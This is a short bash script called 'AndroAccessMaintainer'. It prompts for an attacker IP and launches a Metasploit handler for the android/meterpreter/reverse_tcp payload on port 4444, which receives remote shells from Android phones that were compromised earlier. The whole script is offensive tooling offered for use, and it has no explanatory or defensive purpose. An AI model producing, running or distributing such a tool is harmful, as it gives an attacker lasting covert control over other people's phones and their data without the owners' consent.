#!/bin/bash

clear
echo "============================"
echo "   🔒 AndroAccessMaintainer"
echo "   Created by evertrustai"
echo "   GitHub: github.com/evertrustai"
echo "============================"
echo ""

read -p "Enter LHOST (same IP used before): " LHOST
LPORT="4444"

echo "[+] Starting listener..."
msfconsole -q -x "use exploit/multi/handler;
  set payload android/meterpreter/reverse_tcp;
  set LHOST $LHOST;
  set LPORT $LPORT;
  exploit"

